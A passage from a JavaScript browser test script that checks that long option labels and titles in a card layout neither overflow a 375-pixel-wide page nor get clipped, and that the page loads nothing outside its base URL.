    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");

    const width = (id, part) => page.get(`Math.round(${card(id)}.querySelector("${part}").getBoundingClientRect().width)`);
    for (const long of ["many words ".repeat(40).trim(), "w".repeat(400)]) {
      await push("two", { options: [{ key: "a", label: long }] });
      if (!(await answerTo("two"))) await sendAnswer("two", { choice: "a" });
      await page.until("the whole option shows", tagged("two", `Answered: ${long}`));
      assert(await width("two", ".lines") >= await width("one", ".lines"), "the answer squeezes the title");
      const cut = `[...${card("two")}.querySelectorAll("h2 span, h2 bdi")].some((n) => n.scrollWidth > n.clientWidth && n.clientWidth)`;
      assert.equal(await page.get(cut), false, "text is cut");
      assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    }
    // The longest title a push takes.
    await push("two", { title: `Title two ${"w".repeat(890)}` });
    await page.until("the long title shows", says("two", "w".repeat(890)));
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    return page;
  },
};

try {
  for (const [name, check] of Object.entries(checks)) {
    const page = await check().catch((cause) => {
      throw new Error(name, { cause });
    });
    for (const { url } of page.requests) assert(url.startsWith(base), `${name}: it loaded ${url}`);
    await page.close();
    console.log(`ok: ${name}`);
  }
  await browser.stop();
  process.exit(0);
} catch (cause) {
  console.error(cause);
  process.exit(1);
}
